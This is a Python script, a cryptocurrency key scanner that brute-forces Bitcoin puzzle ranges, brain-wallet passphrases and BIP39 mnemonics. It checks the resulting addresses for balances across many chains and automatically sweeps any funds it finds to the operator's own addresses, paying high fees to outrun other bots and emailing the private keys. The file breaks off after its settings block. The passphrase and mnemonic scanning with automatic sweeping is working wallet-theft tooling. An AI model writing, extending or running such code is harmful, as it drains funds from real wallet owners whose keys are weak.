#!/usr/bin/env python3
"""
Bitcoin puzzle range scanner (low-memory version: works with millions of target addresses)

Files:
  adress.txt : Bitcoin target addresses, legacy (1...), native segwit (bc1...) and
               P2SH-P2WPKH (3...) mixed freely, one per line - bc1 reuses the compressed-
               pubkey hash so it's always free; 3... (domain "p3") only adds zero extra
               per-key cost too, but only when EXTRA_COINS_ENABLED is also on (see P2PKH_COINS)
  adress1.txt: Ethereum target addresses (one per line, 0x... hex; optional)
  adress2.txt: Bitcoin Cash targets (legacy 1... or CashAddr q...; optional)
  adress3.txt: Dash targets (X...; optional)
  adress4.txt: Dogecoin targets (D...; optional)
  adress6.txt: Litecoin targets, all 3 address types mixed freely (optional):
               legacy L..., nested-segwit M..., native segwit ltc1...
  adress7.txt: Tron targets (T...; optional)
  range.txt  : ranges, scanned in file order (starts from puzzle 71 by default)
               one entry per line:  71   or   400000:7FFFFF   (hex)
  range1.txt : optional. When range.txt is finished without a full match, the program
               switches to a RANDOM search inside the ranges of this file. It has no
               limit and keeps going until you stop it (Ctrl+C).
               (if several ranges are listed, each one is picked with equal probability)

Usage:
  python puzzle_scanner.py            -> no address output (default, fastest)
  python puzzle_scanner.py first      -> print only the two pages next to the center point
  python puzzle_scanner.py all        -> print every generated address (very slow)

Memory:
  The address files are NOT kept in RAM. On the first start (and whenever an address file
  changes) they are converted into compact files inside target_cache/ (sorted 20-byte hashes
  + a small Bloom filter). The workers memory-map these files, so all processes share the
  same pages and RAM usage stays small even with tens of millions of addresses.
  Invalid or unsupported lines (P2SH, bech32, wrong coin) are counted and skipped.

Note: generated addresses are never written to disk. Only these files are written:
  prefix_matches.txt : (only if PREFIX_MATCH = True) first PREFIX_LEN characters matched
  found.txt          : full address match (private key hex + address)
  online_hits.txt    : online hits: UTXO coins with balance > 0 or any history,
                       ETH with balance > 0, Tron with USDT balance > 0
  state.json         : progress counters only
  target_cache/      : the compact target files described above

How each range is scanned:
  1) Center point = CENTER_PERCENT of the range (ONE setting - see CENTER_PERCENT below;
     the program also asks for it interactively when it starts, Enter keeps the default)
  2) Each page = 128 keys
  3) PAGES_PER_SIDE (default 1,500,000) pages upward from C and the same number
     downward from C, so the CENTER_PERCENT point sits exactly in the middle of the window
  4) For every key, the Bitcoin addresses (compressed and uncompressed), the Ethereum
     address and (if the files exist) the BCH / Dash / Dogecoin / Litecoin / Tron
     addresses are checked against the target files
  5) Progress is saved every CHUNK_PAGES pages; if the program is interrupted
     it resumes from the last saved point

Matches:
  - Full address match -> private key hex + address saved to found.txt. The search does NOT
    stop by itself (STOP_ON_MATCH = False); it keeps going until you stop it with Ctrl+C.
  - Online check (separate thread): ONE slot per second, in the fixed order of ONLINE_SCHEDULE
    (BTC uncompressed, ETH, BCH, DASH, BTC compressed, DOGE, LTC, BTC bech32/bc1, TRX, BNB,
    MATIC, AVAX, FTM, ARB, OP, repeat). TRX checks both the native TRX balance and USDT
    (TRC20) in one request. The 6 EVM chains (BNB/MATIC/AVAX/FTM/ARB/OP) are balance-check
    only - same address as ETH, no target file, each on its own public RPC (see
    EVM_EXTRA_CHAINS); a balance found there IS swept like every other coin (ETH destination
    is used when the chain has none of its own).
    BTC checks balance AND transaction history. BTC alternates between its two primary esplora
    APIs (blockstream.info <-> mempool.space, max 1 request/second per host) and rotates to
    Guarda's Blockbook API as the emergency third API when both are blocked. All cover every
    BTC address type - legacy 1..., nested segwit 3... AND bech32 (bc1...). Every BTC format
    is checked BOTH online and offline (the old "3... offline only" rule was removed by
    request: all online-checked addresses are offline-checked, and 3... joins the double check).
    Each second a fresh random key of the window being scanned is checked for that slot.
    Every checked address is printed with its balance.

Sweep (SWEEP_ENABLED, SWEEP_ADDRESSES - put your OWN addresses there before relying on this):
  As soon as a key with a REAL balance > 0 turns up (full match with funds, or an online check
  that finds one), the scan pauses, SWEEP_RESERVE_PCT (1% by default) of the balance is left
  behind and 99% is swept to SWEEP_ADDRESSES[coin], starting at FEE_PREMIUM (2.5 = 150% above
  the live "next block" network fee/gas price - deliberately aggressive, since this may be a
  race against a bot and the FIRST transaction should already be near the front of the queue;
  SWEEP_MAX_FEE_FRACTION caps this so it can't eat more than a set share of a small balance),
  and the program waits for a confirmation before resuming:
    - UTXO coins (BTC/BCH/DASH/DOGE/LTC): checked every SWEEP_FAST_POLL_SECONDS for the first
      SWEEP_FAST_POLL_WINDOW seconds (then every SWEEP_POLL_SECONDS); if still unconfirmed
      after SWEEP_BUMP_AFTER seconds, OR the transaction disappears (likely replaced), the fee
      is raised (x SWEEP_BUMP_FACTOR, or the current live rate if that's higher) and a fresh
      transaction is (re)broadcast.
    - Ethereum: same idea with the gas price, resent at the same nonce.
    - Tron/USDT: no fee-bump mechanism exists on Tron; the program just waits.
  EXCEPTION - BTC puzzle finds (BTC_PRIVATE_SUBMIT, OFF by default - public broadcast is the
  recommended default for puzzle 71): when it is turned ON, a BTC key found by a FULL MATCH
  against adress.txt is NOT broadcast publicly at first. The sweep (100%, no change output) is
  sent only to MARA Slipstream's private mempool, so bots never see the public key. The program
  then waits (often hours) for MARA to mine it. Only if Slipstream cannot accept the
  transaction after SLIPSTREAM_SUBMIT_RETRIES attempts, the signed tx is broadcast publicly
  as a last resort so the funds are never stranded. Every signed tx is also saved to
  slipstream_tx.txt for a manual submission at https://slipstream.mara.com/.
  If someone else's transaction wins the race, this is logged and the scan resumes - there is
  nothing left to sweep. IMPORTANT: this moves real funds with real transactions. Test it with
  a tiny, disposable amount before trusting it with a real find, and read the fee/gas settings
  below before using it.

Install:  pip install coincurve pycryptodome
"""

import hashlib
import re
import heapq
import json
import mmap
import multiprocessing as mp
import os
import random
import signal
import sys
import traceback
import threading
import time
import urllib.error
import urllib.request
from bisect import bisect_right
from itertools import islice, zip_longest

# Robust imports with fallbacks
try:
    from coincurve import PrivateKey, PublicKey
    HAVE_COINCURVE = True
except ImportError:
    HAVE_COINCURVE = False
    from cryptography.hazmat.primitives import hashes
    from cryptography.hazmat.primitives.asymmetric import ec
    from cryptography.hazmat.primitives.asymmetric.utils import Prehashed, decode_dss_signature, encode_dss_signature

    class PublicKey:
        def __init__(self, key_bytes: bytes):
            if len(key_bytes) == 32:
                priv_int = int.from_bytes(key_bytes, "big")
                priv = ec.derive_private_key(priv_int, ec.SECP256K1())
                nums = priv.public_key().public_numbers()
                self._x, self._y = nums.x, nums.y
            elif len(key_bytes) in (33, 65):
                pub = ec.EllipticCurvePublicKey.from_encoded_point(ec.SECP256K1(), key_bytes)
                nums = pub.public_numbers()
                self._x, self._y = nums.x, nums.y
            else:
                raise ValueError("Invalid public key length")

        @classmethod
        def from_secret(cls, secret_bytes: bytes):
            return cls(secret_bytes)

        def format(self, compressed: bool = True) -> bytes:
            if compressed:
                return bytes([0x02 if self._y % 2 == 0 else 0x03]) + self._x.to_bytes(32, "big")
            return b"\x04" + self._x.to_bytes(32, "big") + self._y.to_bytes(32, "big")

    class PrivateKey:
        def __init__(self, secret_bytes: bytes):
            self._secret = secret_bytes
            self._priv = ec.derive_private_key(int.from_bytes(secret_bytes, "big"), ec.SECP256K1())

        def sign(self, digest32: bytes, hasher=None) -> bytes:
            der_sig = self._priv.sign(digest32, ec.ECDSA(Prehashed(hashes.SHA256())))
            r, s = decode_dss_signature(der_sig)
            SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
            if s > SECP256K1_N // 2:
                s = SECP256K1_N - s
            return encode_dss_signature(r, s)

        def sign_recoverable(self, digest32: bytes, hasher=None) -> bytes:
            der_sig = self.sign(digest32, hasher=hasher)
            r, s = decode_dss_signature(der_sig)
            SECP256K1_N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141
            if s > SECP256K1_N // 2:
                s = SECP256K1_N - s
            _p = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEFFFFFC2F
            _Gx = 0x79BE667EF9DCBBAC55A06295CE870B07029BFCDB2DCE28D959F2815B16F81798
            _Gy = 0x483ADA7726A3C4655DA4FBFC0E1108A8FD17B448A68554199C47D08FFB10D4B8
            def _inv(k, m): return pow(k, m - 2, m)
            def _p_add(P, Q):
                if P is None: return Q
                if Q is None: return P
                x1, y1 = P; x2, y2 = Q
                if x1 == x2 and y1 != y2: return None
                if x1 == x2: m = (3 * x1 * x1) * _inv(2 * y1, _p) % _p
                else: m = (y2 - y1) * _inv(x2 - x1, _p) % _p
                x3 = (m * m - x1 - x2) % _p
                y3 = (m * (x1 - x3) - y1) % _p
                return (x3, y3)
            def _p_mul(k, P):
                R = None; k = k % SECP256K1_N
                while k > 0:
                    if k & 1: R = _p_add(R, P)
                    P = _p_add(P, P)
                    k >>= 1
                return R
            e = int.from_bytes(digest32, "big") % SECP256K1_N
            priv_int = int.from_bytes(self._secret, "big")
            Q = _p_mul(priv_int, (_Gx, _Gy))
            rhs = _p_add(_p_mul(r, Q), _p_mul(e, (_Gx, _Gy)))
            alpha = (pow(r, 3, _p) + 7) % _p
            beta = pow(alpha, (_p + 1) // 4, _p)
            y_even = beta if beta % 2 == 0 else _p - beta
            sR0 = _p_mul(s, (r, y_even))
            rec = 0 if sR0 == rhs else 1
            return r.to_bytes(32, "big") + s.to_bytes(32, "big") + bytes([rec])

def _pure_keccak256(data: bytes) -> bytes:
    RC = [
        0x0000000000000001, 0x0000000000008082, 0x800000000000808A, 0x8000000080008000,
        0x000000000000808B, 0x0000000080000001, 0x8000000080008081, 0x8000000000008009,
        0x000000000000008A, 0x0000000000000088, 0x0000000080008009, 0x000000008000000A,
        0x000000008000808B, 0x800000000000008B, 0x8000000000008089, 0x8000000000008003,
        0x8000000000008002, 0x8000000000000080, 0x000000000000800A, 0x800000008000000A,
        0x8000000080008081, 0x8000000000008080, 0x0000000080000001, 0x8000000080008008,
    ]
    rotc = [
        [0, 36, 3, 41, 18], [1, 44, 10, 45, 2], [62, 6, 43, 15, 61],
        [28, 55, 25, 21, 56], [27, 20, 39, 8, 14],
    ]
    rate = 136
    d = bytearray(data) + b"\x01"
    while len(d) % rate != (rate - 1): d.append(0x00)
    d.append(0x80)
    state = [[0]*5 for _ in range(5)]
    def rol(v, s): return ((v << s) | (v >> (64 - s))) & 0xFFFFFFFFFFFFFFFF
    for block_start in range(0, len(d), rate):
        block = d[block_start:block_start + rate]
        for i in range(17):
            state[i % 5][i // 5] ^= int.from_bytes(block[i*8:(i+1)*8], "little")
        for round_idx in range(24):
            C = [state[x][0] ^ state[x][1] ^ state[x][2] ^ state[x][3] ^ state[x][4] for x in range(5)]
            D = [C[(x - 1) % 5] ^ rol(C[(x + 1) % 5], 1) for x in range(5)]
            for x in range(5):
                for y in range(5): state[x][y] ^= D[x]
            B = [[0]*5 for _ in range(5)]
            for x in range(5):
                for y in range(5): B[y][(2 * x + 3 * y) % 5] = rol(state[x][y], rotc[x][y])
            for x in range(5):
                for y in range(5): state[x][y] = B[x][y] ^ ((~B[(x + 1) % 5][y]) & B[(x + 2) % 5][y])
            state[0][0] ^= RC[round_idx]
    out = bytearray()
    for y in range(5):
        for x in range(5): out += state[x][y].to_bytes(8, "little")
    return bytes(out[:32])

try:
    from Crypto.Hash import RIPEMD160, keccak
except ImportError:
    class RIPEMD160:
        @classmethod
        def new(cls, data=b""):
            return hashlib.new("ripemd160", data)

    class keccak:
        def __init__(self, digest_bits=256, data=b""):
            self._data = bytearray(data)
        @classmethod
        def new(cls, digest_bits=256, data=b""):
            return cls(digest_bits, data)
        def update(self, data):
            self._data.extend(data)
        def digest(self):
            return _pure_keccak256(bytes(self._data))

# ------------------------- Email Notification (Gmail SMTP) -------------------------
EMAIL_ENABLED = True               # master switch: send startup email + match/balance email
GMAIL_USER = ""                    # your Gmail address, e.g. "mybot@gmail.com"
GMAIL_APP_PASSWORD = ""            # 16-char Gmail App Password (NOT your regular password!)
                                   # Get it at: https://myaccount.google.com/apppasswords
EMAIL_TO = ""                      # where to send notifications (can be same as GMAIL_USER)
EMAIL_CONFIG_FILE = "email_config.json"  # saved credentials so you only enter them once
SMTP_SERVER = "smtp.gmail.com"
SMTP_PORT = 587                    # STARTTLS port

import smtplib
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart

_EMAIL_LOCK = threading.Lock()


def _save_email_config(user: str, password: str, to_addr: str) -> None:
    """Save email config to a local file so the user doesn't have to re-enter it each run."""
    try:
        with open(EMAIL_CONFIG_FILE, "w") as f:
            json.dump({"gmail_user": user, "gmail_app_password": password,
                       "email_to": to_addr}, f)
        os.chmod(EMAIL_CONFIG_FILE, 0o600)  # protect credentials
    except Exception:
        pass


def _load_email_config() -> bool:
    """Load saved email config. Returns True if loaded successfully."""
    global GMAIL_USER, GMAIL_APP_PASSWORD, EMAIL_TO
    try:
        if os.path.exists(EMAIL_CONFIG_FILE):
            with open(EMAIL_CONFIG_FILE) as f:
                cfg = json.load(f)
            GMAIL_USER = cfg.get("gmail_user", "")
            GMAIL_APP_PASSWORD = cfg.get("gmail_app_password", "")
            EMAIL_TO = cfg.get("email_to", "")
            return bool(GMAIL_USER and GMAIL_APP_PASSWORD and EMAIL_TO)
    except Exception:
        pass
    return False


def _prompt_email_config() -> bool:
    """Prompt the user for Gmail credentials and recipient email. Saves for next time."""
    global GMAIL_USER, GMAIL_APP_PASSWORD, EMAIL_TO
    print()
    print("=" * 65)
    print("  EMAIL NOTIFICATION SETUP (Gmail SMTP)")
    print("=" * 65)
    print("  You need a Gmail App Password (16 chars) - NOT your regular password.")
    print("  Get one at: https://myaccount.google.com/apppasswords")
    print("  (Enable 2-Step Verification first if you haven't.)")
    print("-" * 65)
    try:
        GMAIL_USER = input("  Your Gmail address: ").strip()
        if not GMAIL_USER:
            print("  [Email] No Gmail address entered - email notifications DISABLED.")
            return False
        import getpass
        GMAIL_APP_PASSWORD = getpass.getpass("  Gmail App Password (16 chars): ").strip()
        EMAIL_TO = input(f"  Send notifications to (Enter = {GMAIL_USER}): ").strip()
        if not EMAIL_TO:
            EMAIL_TO = GMAIL_USER
    except (EOFError, OSError, KeyboardInterrupt):
        print("\n  [Email] Input cancelled - email notifications DISABLED.")
        return False
    if not GMAIL_APP_PASSWORD or len(GMAIL_APP_PASSWORD) < 8:
        print("  [Email] Password too short - email notifications DISABLED.")
        return False
    _save_email_config(GMAIL_USER, GMAIL_APP_PASSWORD, EMAIL_TO)
    print(f"  [Email] Config saved to {EMAIL_CONFIG_FILE}. Notifications will go to {EMAIL_TO}")
    print("=" * 65)
    return True


def send_email(subject: str, body: str, urgent: bool = False) -> bool:
    """Send an email via Gmail SMTP. Threaded call-safe. Returns True on success.
    HARDENED: a MATCH/balance (urgent) email must NEVER be silently dropped just because
    another email is in flight - urgent mails now WAIT for the lock (bounded to 90s) and
    every send is retried once after 2s on a transient failure. Ordinary (non-urgent)
    emails keep the old never-block behavior (skipped if another send is in progress)."""
    if not EMAIL_ENABLED or not GMAIL_USER or not GMAIL_APP_PASSWORD or not EMAIL_TO:
        return False
    if not _EMAIL_LOCK.acquire(blocking=urgent, timeout=90 if urgent else -1):
        return False  # non-urgent and another email is being sent - skip this one
    try:
        last_err = None
        for attempt in (1, 2):
            try:
                msg = MIMEMultipart("alternative")
                msg["From"] = GMAIL_USER
                msg["To"] = EMAIL_TO
                prefix = "[URGENT] " if urgent else ""
                msg["Subject"] = prefix + subject
                msg.attach(MIMEText(body, "plain", "utf-8"))
                with smtplib.SMTP(SMTP_SERVER, SMTP_PORT, timeout=30) as server:
                    server.ehlo()
                    server.starttls()
                    server.ehlo()
                    server.login(GMAIL_USER, GMAIL_APP_PASSWORD)
                    server.sendmail(GMAIL_USER, [EMAIL_TO], msg.as_string())
                return True
            except Exception as e:
                last_err = e
                if attempt == 1:
                    time.sleep(2)   # one retry for transient network/SMTP hiccups
        if SHOW_ONLINE_ERRORS:
            print(f"  [email] send failed: {last_err}", flush=True)
        return False
    finally:
        _EMAIL_LOCK.release()


def send_email_async(subject: str, body: str, urgent: bool = False) -> None:
    """Send email in a background thread so it never blocks the scan."""
    threading.Thread(target=send_email, args=(subject, body, urgent),
                     daemon=True).start()


def send_startup_email(mode_desc: str) -> None:
    """Send a startup notification email saying the program is running."""
    if not EMAIL_ENABLED:
        return
    body = f"""Bitcoin/Multi-Coin Scanner - STARTUP NOTIFICATION
==================================================

Status: PROGRAM STARTED SUCCESSFULLY
Time: {time.strftime('%Y-%m-%d %H:%M:%S')}

Mode: {mode_desc}

The scanner is now running and checking addresses.
You will receive another email automatically if:
  - A FULL MATCH is found (private key matches a target address)
  - An ONLINE BALANCE > 0 is found on any checked address

This is an automated message. Do not reply.
"""
    send_email_async("Scanner Started: " + mode_desc, body, urgent=False)


def send_match_email(match_info: str, urgent: bool = True) -> None:
    """Send the match/balance email. ALWAYS contains the passphrase (brain wallet) or the
    BIP39 mnemonic words plus the private key (hex + WIF) and every address format, so the
    email alone is enough to recover the funds from anywhere."""
    if not EMAIL_ENABLED:
        return
    body = f"""!!! {'MATCH FOUND - IMMEDIATE ACTION REQUIRED' if urgent else 'HISTORY FOUND - INFORMATIONAL'} !!!

==================================================
Time: {time.strftime('%Y-%m-%d %H:%M:%S')}

{match_info}

==================================================
IMPORTANT:
  - The passphrase / BIP39 mnemonic AND the private key above are ALL you need to
    recover these funds from ANY wallet - keep this email safe.
  - If this was an online balance check, the scanner attempts to sweep automatically
    to your withdrawal addresses (sweep_config.json).
  - If this was an offline target match, the private key has also been saved to found.txt.
  - ACT QUICKLY - other automated systems may also be trying to claim these funds.

This is an automated message from your scanner.
"""
    subject = ("!!! MATCH FOUND !!! " if urgent else "[history] ") + match_info[:80]
    send_email_async(subject, body, urgent=urgent)


def _full_key_block(k: int) -> str:
    """Complete key reference block for emails: private key (hex), WIF (compressed and
    uncompressed) and every address format (BTC legacy comp/uncomp, native segwit, nested,
    ETH/EVM, TRON). The passphrase or mnemonic that generated the key is printed in the
    'range [...]' / 'seed ...' label line above it."""
    try:
        pub = PublicKey.from_secret(k.to_bytes(32, "big"))
        hc = hash160(pub.format(compressed=True))
        hu = hash160(pub.format(compressed=False))
        he = eth_hash(pub.format(compressed=False))
        return chr(10).join([
            f"Private Key (HEX):           {k:064x}",
            f"WIF Key (Compressed):        {privkey_to_wif(k, compressed=True)}",
            f"WIF Key (Uncompressed):      {privkey_to_wif(k, compressed=False)}",
            f"BTC Legacy (Compressed):     {b58check_encode(0x00, hc)}",
            f"BTC Legacy (Uncompressed):   {b58check_encode(0x00, hu)}",
            f"BTC Native SegWit (bc1q...): {segwit_addr_encode('bc', 0, hc)}",
            f"BTC Nested SegWit (3...):    {b58check_encode(0x05, ltc_p2sh_hash(hc))}",
            f"ETH/EVM Address:             {to_checksum_address('0x' + he.hex())}",
            f"TRX/Tron Address:            {b58check_encode(0x41, he)}",
        ])
    except Exception:
        return f"Private Key (HEX): {k:064x}"


# ------------------- Multi-system (6 machines) support -------------------
# When the SAME scanner runs on 6 machines, the passphrase wordlists must NOT overlap,
# otherwise all 6 machines would waste time checking the identical passphrases.
# Every machine therefore gets a fixed SYSTEM ID (1..TOTAL_SYSTEMS):
#   1) read from system_id.json           (created automatically after the first run)
#   2) auto-detected from the hostname    (sys1, system-2, node3, vps4, pc5 ... patterns)
#   3) asked ONCE interactively and saved (later runs start with just: python3 1134.py --bip39-auto)
# The wordlist is then split ROUND-ROBIN: passphrase i goes to system (i % TOTAL_SYSTEMS) + 1,
# so the 6 machines together cover 100% of the list with zero duplicates.
SYSTEM_CONFIG_FILE = "system_id.json"
TOTAL_SYSTEMS = 6


def _save_system_config(sys_id: int) -> None:
    try:
        with open(SYSTEM_CONFIG_FILE, "w") as f:
            json.dump({"id": sys_id, "total": TOTAL_SYSTEMS,
                       "partition": True}, f)
    except Exception:
        pass


def _detect_system_id_from_hostname() -> int:
    """Returns 1..TOTAL_SYSTEMS if the hostname contains a pattern like sys1 / system-2 /
    node3 / vps4 / pc5 / server6, otherwise 0 (= unknown)."""
    try:
        import socket as _socket
        name = (_socket.gethostname() or "").lower()
    except Exception:
        return 0
    m = re.search(r"(?:sys|system|node|vps|pc|machine|host|srv|server)[\s_\-]*([1-9]\d?)",
                  name)
    if m:
        n = int(m.group(1))
        if 1 <= n <= TOTAL_SYSTEMS:
            return n
    return 0


def _get_system_id(allow_prompt: bool = True) -> int:
    """Determines this machine's system ID (1..TOTAL_SYSTEMS). Asked ONCE, then saved."""
    # 1) saved config
    try:
        if os.path.exists(SYSTEM_CONFIG_FILE):
            with open(SYSTEM_CONFIG_FILE) as f:
                cfg = json.load(f)
            sid = int(cfg.get("id", 0))
            if 1 <= sid <= TOTAL_SYSTEMS:
                return sid
    except Exception:
        pass
    # 2) hostname pattern (sys1, vps4 ...)
    sid = _detect_system_id_from_hostname()
    if sid:
        print(f"[SYSTEM] Hostname pattern detected: this is system {sid} of {TOTAL_SYSTEMS} "
              f"(saved to {SYSTEM_CONFIG_FILE})", flush=True)
        _save_system_config(sid)
        return sid
    # 3) one-time interactive prompt
    if allow_prompt and sys.stdin.isatty():
        try:
            print()
            print("=" * 65)
            print(f"  MULTI-SYSTEM SETUP: this scanner runs on {TOTAL_SYSTEMS} machines.")
            print("  Each machine scans a DIFFERENT part of the passphrase list")
            print("  (no passphrase is ever checked twice across the systems).")
            print("-" * 65)
            raw = input(f"  Which system is THIS machine? (1-{TOTAL_SYSTEMS}) [1]: ").strip()
            sid = int(raw) if raw else 1
            if not (1 <= sid <= TOTAL_SYSTEMS):
                print("  Invalid number, using system 1.")
                sid = 1
        except (ValueError, EOFError, OSError, KeyboardInterrupt):
            sid = 1
        _save_system_config(sid)
        print(f"  [SYSTEM] Saved: this is system {sid} of {TOTAL_SYSTEMS} "
              f"({SYSTEM_CONFIG_FILE}). Next runs skip this question.")
        print("=" * 65)
        return sid
    # 4) non-interactive fallback (no prompt possible)
    return 1


def _system_partition_enabled() -> bool:
    """Partitioning of the SHARED wordlists (built-in words + the downloaded GitHub list -
    they are identical on all 6 systems) is ON by default: each system takes its 1/6
    round-robin share, no duplicates. "partition": false in system_id.json turns it off.
    (The LOCAL brainwallets.txt is NOT affected by this flag - see
    _system_local_partition_enabled below.)"""
    try:
        if os.path.exists(SYSTEM_CONFIG_FILE):
            with open(SYSTEM_CONFIG_FILE) as f:
                cfg = json.load(f)
            return bool(cfg.get("partition", True))
    except Exception:
        pass
    return True


def _system_local_partition_enabled() -> bool:
    """The LOCAL brainwallets.txt is scanned IN FULL by its own machine (default): each of
    the 6 servers holds a DIFFERENT ~200k-word file under the same, never-changing name,
    so splitting it would skip 5/6 of that server's unique words.
    ONLY if every server deliberately holds an IDENTICAL brainwallets.txt, put
    "partition_local": true in system_id.json - then it is split 6-ways round-robin too,
    exactly like the shared sources."""
    try:
        if os.path.exists(SYSTEM_CONFIG_FILE):
            with open(SYSTEM_CONFIG_FILE) as f:
                cfg = json.load(f)
            return bool(cfg.get("partition_local", False))
    except Exception:
        pass
    return False


def partition_for_system(items, sys_id: int, total: int = TOTAL_SYSTEMS):
    """Round-robin partition: keeps only the entries that belong to `sys_id`.
    System 1 keeps entries 0, 6, 12 ...; system 2 keeps 1, 7, 13 ... etc.
    Together all systems cover the FULL list exactly once - no duplicates, no gaps.
    Round-robin (instead of cutting the list into 6 blocks) also keeps the most common
    passphrases evenly distributed: every system gets a mix of frequent + rare words."""
    return [item for i, item in enumerate(items) if i % total == (sys_id - 1)]


def apply_system_partition(words, sys_id: int, tag: str = ""):
    """Print + apply the system partition for one wordlist."""
    share = partition_for_system(words, sys_id)
    if TOTAL_SYSTEMS > 1:
        print(f"[SYSTEM] {tag}: {len(words):,} passphrases total -> system {sys_id} scans "
              f"{len(share):,} (split {TOTAL_SYSTEMS}-ways, no duplicates)", flush=True)
    return share


# ------------------- Withdrawal (sweep) destination config -------------------
# The destination addresses the balances are AUTOMATICALLY swept to when a funded key
# is found. Stored in sweep_config.json so no command line arguments are needed:
#   python3 1134.py --bip39-auto        <- that's all the user ever types
# On the first interactive run the program asks for the addresses ONCE and saves them.
# sweep_config.json can also be edited by hand at any time:
#   {"BTC": "1...", "ETH": "0x...", "TRX": "T...", "BCH": "", "DOGE": "", "DASH": "", "LTC": ""}
SWEEP_CONFIG_FILE = "sweep_config.json"


def _save_sweep_config() -> None:
    try:
        with open(SWEEP_CONFIG_FILE, "w") as f:
            json.dump({k: SWEEP_ADDRESSES.get(k, "") for k in
                       ("BTC", "ETH", "TRX", "BCH", "DASH", "DOGE", "LTC")}, f, indent=2)
    except Exception:
        pass


def _load_sweep_config() -> bool:
    """Loads sweep_config.json into SWEEP_ADDRESSES. Each address is validated; invalid
    ones (typo) are skipped with a warning so a broken destination can never eat a sweep.
    Returns True if any VALID address was set."""
    loaded_any = False
    try:
        if os.path.exists(SWEEP_CONFIG_FILE):
            with open(SWEEP_CONFIG_FILE) as f:
                cfg = json.load(f)
            for coin, addr in (cfg or {}).items():
                if not (isinstance(addr, str) and addr.strip()):
                    continue
                coin_u = coin.upper()
                valid, res = validate_destination_address(coin_u, addr)
                if valid:
                    SWEEP_ADDRESSES[coin_u] = res
                    loaded_any = True
                else:
                    print(f"[SWEEP] WARNING: {coin} address in {SWEEP_CONFIG_FILE} is "
                          f"INVALID ({res}) - ignored, fix the file.", flush=True)
    except Exception:
        pass
    return loaded_any


def _prompt_sweep_config() -> bool:
    """Ask ONCE for the withdrawal destination addresses and save them to sweep_config.json.
    Pressing Enter skips a coin (funds of that coin are then left in place and only reported
    by email). Everything can be changed later by editing sweep_config.json directly."""
    print()
    print("=" * 65)
    print("  WITHDRAWAL (SWEEP) ADDRESSES - one-time setup")
    print("  When the scanner finds a balance it AUTOMATICALLY withdraws it")
    print("  to the addresses below (and emails you the private key first).")
    print("  Press Enter to skip a coin. Saved to " + SWEEP_CONFIG_FILE)
    print("-" * 65)
    try:
        btc = input("  BTC withdrawal address (1.../3.../bc1...): ").strip()
        eth = input("  ETH/EVM withdrawal address (0x...): ").strip()
        trx = input("  TRON withdrawal address (T...) [TRX + USDT]: ").strip()
    except (EOFError, OSError, KeyboardInterrupt):
        print("\n  [sweep] Input cancelled - no withdrawal addresses saved.")
        return False
    ok_any = False
    for coin, addr in (("BTC", btc), ("ETH", eth), ("TRX", trx)):
        if not addr:
            continue
        valid, res = validate_destination_address(coin, addr)
        if valid:
            SWEEP_ADDRESSES[coin] = res
            ok_any = True
            print(f"  [sweep] {coin}: OK -> {res}")
        else:
            print(f"  [sweep] {coin}: INVALID ({res}) - skipped, not saved.")
    if ok_any:
        _save_sweep_config()
        print(f"  [sweep] Saved to {SWEEP_CONFIG_FILE} - edit this file to change them later.")
    else:
        print("  [sweep] No valid address entered - balances will be reported by email only.")
    print("=" * 65)
    return ok_any


def _setup_sweep_addresses(interactive_ok: bool) -> None:
    """Full startup flow for sweep destinations: file first, then one-time prompt."""
    # CLI arguments were already applied to SWEEP_ADDRESSES before this call.
    from_cli = bool(SWEEP_ADDRESSES.get("BTC") or SWEEP_ADDRESSES.get("ETH")
                    or SWEEP_ADDRESSES.get("TRX"))
    loaded = _load_sweep_config()
    if loaded:
        print(f"[SWEEP] Withdrawal addresses loaded from {SWEEP_CONFIG_FILE}:", flush=True)
        for coin in ("BTC", "ETH", "TRX"):
            a = SWEEP_ADDRESSES.get(coin, "")
            if a:
                print(f"         {coin:4s} -> {a}", flush=True)
    if not loaded and not from_cli and interactive_ok:
        _prompt_sweep_config()
    if not (SWEEP_ADDRESSES.get("BTC") or SWEEP_ADDRESSES.get("ETH")
            or SWEEP_ADDRESSES.get("TRX")):
        print("[SWEEP] No withdrawal address configured yet - found balances will be emailed "
              "(passphrase/mnemonic + private key) but NOT auto-withdrawn.", flush=True)


# ------------------------- Settings -------------------------
PAGE_SIZE = 128
PAGES_PER_SIDE = 1_500_000          # pages upward from the center and the same number downward
CENTER_PERCENT = 49.9                # <-- THE ONLY PLACE to change the center-point percent.
                                     # Everything else (center_point(), the startup prompt,
                                     # the summary printout) reads this one value - nothing
                                     # else in the file needs touching. 0 < CENTER_PERCENT < 100.
MAX_STEPS_PER_RANGE = 1             # 1 = only this window; 0 = keep widening until the range edges
CONTINUOUS = True                   # automatically move on to the next range
CHUNK_PAGES = 20_000                # save progress after this many pages
PROGRESS_SECONDS = 30               # print a progress line every N seconds
PREFIX_LEN = 8                      # number of leading characters for a partial match
WORKERS = None                      # None = all CPU cores minus one (min 1; 1 = no Pool). Or set a number
STOP_ON_MATCH = False               # False = keep searching after a full match (stop with Ctrl+C)
SWEEP_RESERVE_PCT = 0.0             # 0.0 = 100% swept to your destination address (0% left behind)
FEE_PREMIUM = 2.0                   # the sweep's STARTING fee/gas price = this x the live "next
                                     # block" network rate - aggressive ON PURPOSE: this is
                                     # racing a possible bot, so the very FIRST transaction
                                     # should already be near the front of the queue instead
                                     # of relying on bump cycles to slowly catch up
SWEEP_MAX_FEE_FRACTION = 0.25       # safety cap paired with the aggressive premium above: the
                                     # fee is never allowed to eat more than this fraction of
                                     # the balance being swept, so a high premium can't
                                     # accidentally consume a SMALL balance entirely
DUST_LIMIT = 546                    # UTXO coins: a "leave some behind" output below this is invalid/wasteful
PREFIX_MATCH = False                # partial (8-char) BTC matches; needs RAM and gives only noise
PREFIX_MAX_TARGETS = 200_000        # prefix matching is disabled above this many BTC addresses

TARGET_CACHE_DIR = "target_cache"   # compact copies of the address files (built automatically)
BLOOM_BITS_PER_ITEM = 24            # Bloom filter size: 24 bits (3 bytes) per address
SORT_CHUNK = 400_000                # addresses sorted in RAM at once while building the cache

ONLINE_CHECK = True                 # online check master switch (--no-online / --offline turns it off)
ONLINE_INTERVAL = 1                 # one slot every N seconds (round-robin over ONLINE_SCHEDULE)
